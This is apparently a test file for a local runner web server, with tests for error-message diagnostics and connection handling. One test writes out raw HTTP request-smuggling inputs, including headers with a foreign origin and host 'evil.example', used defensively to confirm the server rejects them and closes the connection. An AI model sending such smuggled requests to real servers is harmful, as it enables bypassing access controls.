    """runner-fidelity#6: every refusal run.py can give on resume has an explanation."""

    def diagnose(self, console, context=None, **job):
        folder = self.root / "state" / "jobs" / "job-1"
        write(folder / "console.log", "$ python -B run.py search --resume\n" + console + "\n")
        job = dict(
            {
                "id": "job-1",
                "kind": "resume",
                "exit_code": 1,
                "argv": ["/opt/runner/bin/python", "-B", "run.py"],
            },
            **job,
        )
        return self.app.diagnose(job, context)

    def test_resume_refusals_are_explained(self):
        cases = {
            "Error: Candidate source or prompts changed since frozen: /m/harness1": "already frozen",
            "Error: Candidate source changed since it was frozen": "already frozen",
            "Error: Selected candidate changed since evaluation": "already frozen",
            "Error: Exported harness or prompts changed": "best/",
            "Error: Harness origin does not match this run/round": "belongs to another run",
            "Error: Resume requires unchanged configuration, problem set, answers, seed harness, "
            "judge, and runner/prompts": "Validate",
            "Error: The seed harness changed since this run started; start a new run": "seed harness",
        }
        for console, expected in cases.items():
            with self.subTest(console=console):
                found = self.diagnose(console)
                self.assertEqual(found["summary"], console)
                self.assertEqual(len(found["hints"]), 1, found)
                self.assertIn(expected, found["hints"][0])

    def test_pause_lock_and_refusal_failures_are_explained(self):
        """The failures that came with pausing and continuing, the run lock, retries and refusals."""
        cases = {
            "Error: Resume requires unchanged runner code: runner code: run.py was changed. Undo the "
            "change or start a new run (a new search.run_dir). To continue with the new runner code "
            "anyway, add --accept-runner-changes (earlier rounds were evaluated with the old code).": (
                "accept",
                2,
            ),
            "Error: Another search is running in /r/run (it holds /r/run/.lock); wait for it to end "
            "or stop it first": ("Wait for it to end", 1),
            "Error: Target failed; resume to retry. call-007 failed: InfrastructureError: Codex did "
            "not complete successfully (the provider refused the request: The 'gpt-6.1-sol' model is "
            "not supported when using Codex with a ChatGPT account.)": ("choose another model", 4),
            "Error: Proposal failed (unscored); resume to retry. See /m/harness2/proposal-001: "
            "InfrastructureError: Claude Code did not complete successfully (the provider refused the "
            "request: API Error: 400 Claude Code 2.1.269 does not support this model; version 2.1.280 or "
            "newer is required. Run 'claude update')": ("claude update", 4),
        }
        for console, (expected, count) in cases.items():
            with self.subTest(console=console[:60]):
                hints = self.diagnose(console)["hints"]
                self.assertIn(expected.lower(), " ".join(hints).lower())
                self.assertEqual(len(hints), min(count, 3), hints)
        # The provider's words lead: the specific advice comes before the general one.
        hints = self.diagnose(list(cases)[2])["hints"]
        self.assertIn("Choose another model in Settings", hints[0])

    def test_problem_set_failures_point_to_the_problems_page(self):
        for console in (
            "Error: Set benchmark.path in your workflow YAML before running",
            (
                "Error: No problems found in /r/jobs: add one file per problem (.md, .txt, .tex or "
                "no extension; the file name without its extension is the id)"
            ),
            (
                "Error: Problem file is not UTF-8 text: p1 (byte 3); a problem file must hold the "
                "statement as plain text (Markdown or LaTeX)"
            ),
            (
                "Error: Problem file is not text (it contains NUL bytes): p1; a problem file must "
                "hold the statement as plain text (Markdown or LaTeX)"
            ),
            "Error: Problem set not found: /r/jobs",
            "Error: Links are not supported in the problem folder: /r/jobs/p1.md",
            "Error: Two problem files have the id 'p1': p1.md and p1.txt",
            "Error: Empty problem statement: p1 (p1.md)",
            "Error: Problem IDs collide on a case-insensitive filesystem: P1",
        ):
            with self.subTest(console=console):
                hints = self.diagnose(console, kind="check")["hints"]
                self.assertEqual(len(hints), 1, hints)
                self.assertIn("Problems page", hints[0])

    @needs_runner
    def test_the_problem_set_markers_are_run_py_s_own_words(self):
        empty = self.root / "jobs"
        empty.mkdir()
        for path in (empty, self.root / "missing", ""):
            benchmark = {
                "path": str(path),
                "id_column": "id",
                "problem_column": "p",
                "batch_size": 0,
            }
            with self.subTest(path=path), self.assertRaises(ValueError) as raised:
                run.load_problems(benchmark)
            hints = self.diagnose(f"Error: {raised.exception}", kind="check")["hints"]
            self.assertTrue(hints and "Problems page" in hints[0], hints)

    def test_no_hint_speaks_of_the_old_judge_or_the_paper_snapshot(self):
        for marker, hint in server.HINTS:
            for word in ("pydantic", "judge.python:", "Judge Python", "snapshot", "0.5"):
                self.assertNotIn(word, hint, marker)

    def test_import_errors_name_the_python_that_failed(self):
        hints = self.diagnose("ModuleNotFoundError: No module named 'yaml'")["hints"]
        self.assertEqual(len(hints), 1)
        self.assertIn("The Python that runs run.py (/opt/runner/bin/python)", hints[0])
        self.assertIn("(yaml)", hints[0])
        self.assertIn("Open System", hints[0])

    def test_a_stopped_job_needs_no_guessing(self):
        found = self.diagnose("Error: Judge failed; resume to retry", stop_requested=True)
        self.assertEqual(found["hints"], [server.STOPPED])

    def test_a_job_that_printed_no_error_is_described_by_how_it_ended(self):
        """The last line of the console is not a reason; a process killed from outside prints none."""
        console = "Candidate 1/2\n  challenger problem 2/2: demo-bfs"
        killed = self.diagnose(console, exit_code=-9)
        self.assertIn("SIGKILL", killed["summary"])
        self.assertIn(
            "The last line it printed: challenger problem 2/2: demo-bfs", killed["summary"]
        )
        self.assertEqual(killed["hints"], [server.STOPPED])
        unknown = self.diagnose(console, exit_code=None)
        self.assertIn("not recorded", unknown["summary"])
        self.assertEqual(unknown["hints"], [])
        self.assertIn("exited with code 3", self.diagnose(console, exit_code=3)["summary"])
        self.assertEqual(
            self.diagnose("Error: Judge failed; resume to retry", exit_code=1)["summary"][:19],
            "Error: Judge failed",
        )


class ConnectionTests(ServerCase):
    """security#5 and compat-robustness#7: rejected requests, unexpected errors and dropped connections."""

    def statuses(self, answer):
        return [
            line.split(b" ", 2)[1] for line in answer.split(b"\r\n") if line.startswith(b"HTTP/1.")
        ]

    def smuggle(self, head, inner=None):
        inner = (
            inner or f"GET /static/api.js HTTP/1.1\r\nHost: 127.0.0.1:{self.port}\r\n\r\n".encode()
        )
        head = head.replace("LENGTH", str(len(inner))).replace("HOST", f"127.0.0.1:{self.port}")
        return self.raw(head.encode() + inner)

    def test_a_rejected_request_cannot_carry_a_second_one_in_its_body(self):
        cases = {
            "foreign origin": ("POST /api/export HTTP/1.1\r\nHost: HOST\r\nOrigin: http://evil.example\r\nContent-Type: text/plain\r\nContent-Length: LENGTH\r\n\r\n", b"403"),
            "foreign host": ("GET /api/bootstrap HTTP/1.1\r\nHost: evil.example\r\nContent-Length: LENGTH\r\n\r\n", b"403"),
            "not json": ("POST /api/export HTTP/1.1\r\nHost: HOST\r\nContent-Type: text/plain\r\nContent-Length: LENGTH\r\n\r\n", b"415"),
            "no token, GET with a body": ("GET /api/bootstrap HTTP/1.1\r\nHost: HOST\r\nContent-Length: LENGTH\r\n\r\n", b"401"),
            "no length": ("POST /api/export HTTP/1.1\r\nHost: HOST\r\nContent-Type: application/json\r\nTransfer-Encoding: chunked\r\n\r\n", b"411"),
            "too large": ("POST /api/export HTTP/1.1\r\nHost: HOST\r\nContent-Type: application/json\r\nContent-Length: 99999999\r\n\r\n", b"413"),
            "unknown endpoint, GET with a body": ("GET /api/nothing HTTP/1.1\r\nHost: HOST\r\nContent-Length: LENGTH\r\n\r\n", b"404"),
            "static file, GET with a body": ("GET /static/api.js HTTP/1.1\r\nHost: HOST\r\nContent-Length: LENGTH\r\n\r\n", b"200"),
        }  # fmt: skip
        for name, (head, expected) in cases.items():
            with self.subTest(case=name):
                answer, closed = self.smuggle(head)
                self.assertEqual(self.statuses(answer), [expected])
                self.assertIn(b"\r\nConnection: close\r\n", answer)
                self.assertTrue(closed, "the server kept the connection open")

    def test_a_rejected_request_with_a_large_body_still_gets_its_answer(self):
        """A connection closed with unread data is reset, and the reset can overtake the answer."""
        for _ in range(10):
            status, answer = self.request(
                "POST", "/api/export", body="x" * 600_000, headers={"Content-Type": "text/plain"}
            )
            self.assertEqual((status, answer), (415, {"error": "Requests must be JSON."}))

    def test_a_request_without_the_token_ends_its_connection(self):
        body = b'{"format": "csv"}'
        inner = (
            f"POST /api/export HTTP/1.1\r\nHost: 127.0.0.1:{self.port}\r\nContent-Type: application/json\r\nContent-Length: {len(body)}\r\n\r\n".encode()
            + body
        )
        answer, closed = self.raw(inner + inner)
        self.assertEqual((self.statuses(answer), closed), ([b"401"], True))

    def test_an_accepted_connection_is_still_reused(self):
        connection = http.client.HTTPConnection("127.0.0.1", self.port, timeout=30)
        self.addCleanup(connection.close)
        headers = {"X-MH-Token": self.token, "Content-Type": "application/json"}
        body = json.dumps({"config": str(write(self.root / "w.yaml", WORKFLOW)), "format": "csv"})
        for _ in range(3):
            connection.request("POST", "/api/export", body=body, headers=headers)
            response = connection.getresponse()
            self.assertEqual((response.status, json.loads(response.read())["calls"]), (200, 0))
            self.assertIsNone(response.getheader("Connection"))
            connection.request("GET", "/api/configs", headers=headers)
            response = connection.getresponse()
            self.assertEqual(response.status, 200)
            response.read()
        self.assertIsNotNone(
            connection.sock, "the server closed a connection it had no reason to close"
        )

    def test_an_unexpected_error_is_one_json_answer_and_one_line_in_the_terminal(self):
        def broken(app, query):
            return {}.missing  # An AttributeError, as a damaged file can cause deep inside a scan.

        self.swap(server, "GET_ROUTES", dict(server.GET_ROUTES, **{"/api/configs": broken}))
        terminal = io.StringIO()
        with contextlib.redirect_stderr(terminal):
            answers = [self.get("/api/configs") for _ in range(4)]
        for status, answer in answers:
            self.assertEqual(status, 500)
            self.assertIn("AttributeError", answer["error"])
            self.assertLess(len(answer["error"]), 400)
        printed = terminal.getvalue()
        self.assertEqual(len(printed.splitlines()), 1, printed)
        self.assertIn("GET /api/configs", printed)
        self.assertIn("AttributeError", printed)
        self.assertNotIn("Traceback", printed)
        self.assertEqual(self.get("/api/bootstrap")[0], 200)

    def test_text_that_utf8_cannot_hold_still_reaches_the_page(self):
        """Half of a surrogate pair (a CLI can cut a string inside an emoji) must not cost the whole answer."""
        self.swap(
            server,
            "GET_ROUTES",
            dict(server.GET_ROUTES, **{"/api/configs": lambda app, query: {"text": "cut \ud83d"}}),
        )
        self.assertEqual(self.get("/api/configs"), (200, {"text": "cut ?"}))

    def test_bad_request_values_are_the_requests_fault_not_a_server_error(self):
        started = self.record_starts()
        self.swap(
            server, "ROOT", self.root
        )  # A demo that started after all would not land in the checkout.
        terminal = io.StringIO()
        with contextlib.redirect_stderr(terminal):
            self.assertEqual(
                self.get("/api/job/log", id="x", offset="abc"),
                (400, {"error": "'offset' must be a whole number."}),
            )
            self.assertEqual(self.get("/api/file", path="a\x00b")[0], 400)
            self.assertEqual(self.get("/api/config", path="a\x00b.yaml")[0], 400)
            self.assertEqual(self.post("/api/export", config=["w.yaml"])[0], 400)
            self.assertEqual(self.post("/api/config/preview", form="text")[0], 400)
            self.assertEqual(self.post("/api/job/start", kind="demo", rounds="many")[0], 400)
            self.assertEqual(self.request("POST", "/api/export", body="[" * 100000)[0], 400)
        self.assertEqual((terminal.getvalue(), started), ("", []))

    def test_a_browser_that_goes_away_leaves_no_traceback(self):
        release = threading.Event()

        def slow(app, query):
            release.wait(10)
            return {"padding": "x" * 4_000_000}

        self.swap(server, "GET_ROUTES", dict(server.GET_ROUTES, **{"/api/configs": slow}))
        terminal = io.StringIO()
        with contextlib.redirect_stderr(terminal):
            sock = socket.create_connection(("127.0.0.1", self.port), timeout=10)
            sock.sendall(
                f"GET /api/configs HTTP/1.1\r\nHost: 127.0.0.1:{self.port}\r\nX-MH-Token: {self.token}\r\n\r\n".encode()
            )
            time.sleep(0.2)
            linger = struct.pack("hh" if os.name == "nt" else "ii", 1, 0)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, linger)
            sock.close()  # Reset, as a closed tab does: the answer has nowhere to go.
            release.set()
            time.sleep(0.5)
            try:
                raise BrokenPipeError(32, "Broken pipe")
            except BrokenPipeError:
                self.server.handle_error(None, ("127.0.0.1", 1))
            try:
                raise RuntimeError("something else")
            except RuntimeError:
                self.server.handle_error(None, ("127.0.0.1", 1))
            self.assertEqual(self.get("/api/bootstrap")[0], 200)
        printed = terminal.getvalue()
        self.assertEqual(len(printed.splitlines()), 1, printed)
        self.assertIn("RuntimeError: something else", printed)
        self.assertNotIn("Traceback", printed)


if __name__ == "__main__":
    unittest.main()
